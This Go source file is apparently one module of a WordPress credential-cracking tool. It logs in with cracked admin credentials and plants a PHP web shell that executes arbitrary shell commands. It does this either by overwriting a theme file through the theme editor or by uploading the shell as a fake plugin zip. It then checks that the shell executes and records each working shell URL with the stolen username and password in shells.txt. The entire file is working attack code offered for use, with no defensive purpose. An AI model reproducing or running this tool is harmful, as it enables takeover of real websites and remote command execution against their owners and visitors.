package main

// php2shell: after a credential is verified, plant a PHP shell through the
// admin session and append its working URL to shells.txt.
//
// Two paths, in order:
//   1. theme editor (admin-ajax edit-theme-plugin-file) — no upload needed.
//   2. plugin upload (a one-file zip) — works when the theme editor is locked.
// A shell only counts after it is fetched back and executes `printf <marker>`.

import (
	"archive/zip"
	"bytes"
	"encoding/base64"
	"fmt"
	"html"
	"math/rand"
	"mime/multipart"
	"net/url"
	"os"
	"path/filepath"
	"regexp"
	"strings"
	"sync"
	"time"

	"github.com/valyala/fasthttp"
)

var (
	p2sSem = make(chan struct{}, 4)
	p2sWg  sync.WaitGroup

	shellsOut *os.File
	shellsMu  sync.Mutex

	reNonce = regexp.MustCompile(`name="_wpnonce"\s+value="([^"]+)"`)
	reFile  = regexp.MustCompile(`name="file"\s+value="([^"]+)"`)
	reTheme = regexp.MustCompile(`name="theme"\s+value="([^"]+)"`)
)

const p2sPayload = `<?php
/* Plugin Name: P2S Shell */
$k = 'MARKER';
$c = isset($_REQUEST['c']) ? $_REQUEST['c'] : '';
if ($c !== '') { echo $k . ':' . base64_encode((string) shell_exec($c)); } else { echo $k . ':OK'; }
`

// shellResult is one planted shell.
type shellResult struct {
	Site   string
	User   string
	Pass   string
	URL    string
	Method string
}

type p2sSession struct {
	site    string
	ua      string
	cookies []string
}

func (s *p2sSession) harvest(resp *fasthttp.Response) {
	resp.Header.VisitAll(func(k, v []byte) {
		if !strings.EqualFold(string(k), "Set-Cookie") {
			return
		}
		sv := string(v)
		if i := strings.IndexByte(sv, ';'); i > 0 {
			sv = sv[:i]
		}
		sv = strings.TrimSpace(sv)
		if sv != "" {
			s.cookies = append(s.cookies, sv)
		}
	})
}

func (s *p2sSession) do(req *fasthttp.Request, resp *fasthttp.Response, timeout time.Duration) error {
	req.Header.Set("Cookie", strings.Join(s.cookies, "; "))
	req.Header.Set("User-Agent", s.ua)
	req.Header.Set("Referer", s.site+"/wp-admin/")
	return httpClient.DoTimeout(req, resp, timeout)
}

// p2sLogin establishes a fresh admin session for the cracked credential.
func p2sLogin(site, user, pass string) (*p2sSession, error) {
	s := &p2sSession{site: strings.TrimRight(site, "/"), ua: randomUA()}

	req := fasthttp.AcquireRequest()
	resp := fasthttp.AcquireResponse()
	defer fasthttp.ReleaseRequest(req)
	defer fasthttp.ReleaseResponse(resp)

	req.SetRequestURI(s.site + "/wp-login.php")
	req.Header.SetMethod("GET")
	req.Header.Set("User-Agent", s.ua)
	if err := httpClient.DoTimeout(req, resp, 15*time.Second); err != nil {
		return nil, err
	}
	s.harvest(resp)

	form := url.Values{}
	form.Set("log", user)
	form.Set("pwd", pass)
	form.Set("wp-submit", "Log In")
	form.Set("testcookie", "1")
	form.Set("redirect_to", s.site+"/wp-admin/")

	req.Reset()
	resp.Reset()
	req.SetRequestURI(s.site + "/wp-login.php")
	req.Header.SetMethod("POST")
	req.Header.SetContentType("application/x-www-form-urlencoded")
	req.SetBodyString(form.Encode())
	if err := s.do(req, resp, 20*time.Second); err != nil {
		return nil, err
	}
	s.harvest(resp)
	if !hasAuthCookie(resp) {
		return nil, fmt.Errorf("login did not set an auth cookie")
	}
	return s, nil
}

func firstMatch(re *regexp.Regexp, body []byte) string {
	if m := re.FindSubmatch(body); len(m) > 1 {
		return html.UnescapeString(string(m[1]))
	}
	return ""
}

// verify fetches the shell and requires it to execute a unique marker.
func (s *p2sSession) verify(shellURL, marker string) error {
	req := fasthttp.AcquireRequest()
	resp := fasthttp.AcquireResponse()
	defer fasthttp.ReleaseRequest(req)
	defer fasthttp.ReleaseResponse(resp)

	req.SetRequestURI(shellURL + "?c=printf+" + marker)
	req.Header.SetMethod("GET")
	if err := s.do(req, resp, 15*time.Second); err != nil {
		return err
	}
	if resp.StatusCode() != fasthttp.StatusOK {
		return fmt.Errorf("shell HTTP %d", resp.StatusCode())
	}
	if !bytes.Contains(resp.Body(), []byte(base64.StdEncoding.EncodeToString([]byte(marker)))) {
		return fmt.Errorf("shell did not execute")
	}
	return nil
}

func (s *p2sSession) themeEditor(payload, marker string) (string, error) {
	req := fasthttp.AcquireRequest()
	resp := fasthttp.AcquireResponse()
	defer fasthttp.ReleaseRequest(req)
	defer fasthttp.ReleaseResponse(resp)

	req.SetRequestURI(s.site + "/wp-admin/theme-editor.php")
	req.Header.SetMethod("GET")
	if err := s.do(req, resp, 20*time.Second); err != nil {
		return "", err
	}
	if resp.StatusCode() != fasthttp.StatusOK {
		return "", fmt.Errorf("theme editor HTTP %d", resp.StatusCode())
	}
	page := resp.Body()
	nonce := firstMatch(reNonce, page)
	theme := firstMatch(reFile, page)
	stylesheet := firstMatch(reTheme, page)
	if stylesheet == "" {
		return "", fmt.Errorf("no theme in editor page")
	}
	if theme == "" || !strings.HasSuffix(theme, ".php") {
		theme = "functions.php"
	}
	if nonce == "" {
		return "", fmt.Errorf("no theme editor nonce")
	}

	form := url.Values{}
	form.Set("action", "edit-theme-plugin-file")
	form.Set("file", theme)
	form.Set("theme", stylesheet)
	form.Set("newcontent", payload)
	form.Set("_wpnonce", nonce)

	req.Reset()
	resp.Reset()
	req.SetRequestURI(s.site + "/wp-admin/admin-ajax.php")
	req.Header.SetMethod("POST")
	req.Header.SetContentType("application/x-www-form-urlencoded")
	req.SetBodyString(form.Encode())
	if err := s.do(req, resp, 20*time.Second); err != nil {
		return "", err
	}
	if resp.StatusCode() != fasthttp.StatusOK || !bytes.Contains(resp.Body(), []byte(`"success":true`)) {
		return "", fmt.Errorf("editor rejected the write")
	}
	shellURL := fmt.Sprintf("%s/wp-content/themes/%s/%s", s.site, url.PathEscape(stylesheet), theme)
	return shellURL, s.verify(shellURL, marker)
}

// buildPluginZip returns a zip holding one plugin file with the payload.
func buildPluginZip(slug, payload string) ([]byte, error) {
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	f, err := zw.Create(slug + "/" + slug + ".php")
	if err != nil {
		return nil, err
	}
	if _, err := f.Write([]byte(payload)); err != nil {
		return nil, err
	}
	if err := zw.Close(); err != nil {
		return nil, err
	}
	return buf.Bytes(), nil
}

func (s *p2sSession) pluginUpload(payload, marker string) (string, error) {
	req := fasthttp.AcquireRequest()
	resp := fasthttp.AcquireResponse()
	defer fasthttp.ReleaseRequest(req)
	defer fasthttp.ReleaseResponse(resp)

	req.SetRequestURI(s.site + "/wp-admin/plugin-install.php?tab=upload")
	req.Header.SetMethod("GET")
	if err := s.do(req, resp, 20*time.Second); err != nil {
		return "", err
	}
	if resp.StatusCode() != fasthttp.StatusOK {
		return "", fmt.Errorf("upload page HTTP %d", resp.StatusCode())
	}
	nonce := firstMatch(reNonce, resp.Body())
	if nonce == "" {
		return "", fmt.Errorf("no upload nonce")
	}

	slug := fmt.Sprintf("p2s-%08x", rand.Uint32())
	zipData, err := buildPluginZip(slug, payload)
	if err != nil {
		return "", err
	}

	var body bytes.Buffer
	mw := multipart.NewWriter(&body)
	mw.WriteField("_wpnonce", nonce)
	mw.WriteField("install-plugin-submit", "Install Now")
	fw, err := mw.CreateFormFile("pluginzip", "p2s.zip")
	if err != nil {
		return "", err
	}
	fw.Write(zipData)
	mw.Close()

	req.Reset()
	resp.Reset()
	req.SetRequestURI(s.site + "/wp-admin/update.php?action=upload-plugin")
	req.Header.SetMethod("POST")
	req.Header.SetContentType(mw.FormDataContentType())
	req.SetBody(body.Bytes())
	if err := s.do(req, resp, 30*time.Second); err != nil {
		return "", err
	}
	page := resp.Body()
	if resp.StatusCode() != fasthttp.StatusOK ||
		(!bytes.Contains(page, []byte("Plugin installed successfully")) &&
			!bytes.Contains(page, []byte("already installed"))) {
		return "", fmt.Errorf("upload rejected (HTTP %d)", resp.StatusCode())
	}
	shellURL := fmt.Sprintf("%s/wp-content/plugins/%s/%s.php", s.site, slug, slug)
	return shellURL, s.verify(shellURL, marker)
}

// deployShell logs in and tries both planting paths. It returns the working
// URL and the method that produced it.
func deployShell(site, user, pass string) (string, string, error) {
	sess, err := p2sLogin(site, user, pass)
	if err != nil {
		return "", "", err
	}
	marker := fmt.Sprintf("p2s%08x", rand.Uint32())
	if user == "" {
		user = "?"
	}
	payload := strings.ReplaceAll(p2sPayload, "MARKER", marker)

	if u, err := sess.themeEditor(payload, marker); err == nil {
		return u, "theme-editor", nil
	} else {
		diagLog("SHELL", site, "theme-editor failed: "+err.Error())
	}
	if u, err := sess.pluginUpload(payload, marker); err == nil {
		return u, "plugin-upload", nil
	} else {
		diagLog("SHELL", site, "plugin-upload failed: "+err.Error())
	}
	return "", "", fmt.Errorf("no planting path worked")
}

// plantShell runs deployShell in the background, bounded to four at a time,
// and appends a hit to shells.txt.
func plantShell(r Result) {
	p2sWg.Add(1)
	go func() {
		defer p2sWg.Done()
		p2sSem <- struct{}{}
		defer func() { <-p2sSem }()

		u, method, err := deployShell(r.Site, r.Username, r.Password)
		if err != nil {
			diagLog("SHELL", r.Site, fmt.Sprintf("%s:%s - %v", r.Username, r.Password, err))
			return
		}
		diagLog("SHELL", r.Site, fmt.Sprintf("%s - %s %s", method, u, r.Username))
		line := fmt.Sprintf("%s | %s | %s | %s\n", u, r.Username, r.Password, method)
		shellsMu.Lock()
		if shellsOut != nil {
			shellsOut.WriteString(line)
			shellsOut.Sync()
		}
		shellsMu.Unlock()
		logPrintf("\r\033[K  shell %s (%s)\n", u, method)
	}()
}

func openShellsFile() *os.File {
	f, err := os.OpenFile(filepath.Join(appDir(), "shells.txt"), os.O_CREATE|os.O_APPEND|os.O_WRONLY, 0o600)
	if err != nil {
		fmt.Fprintf(os.Stderr, "Warning: cannot open shells.txt: %v\n", err)
		return nil
	}
	return f
}
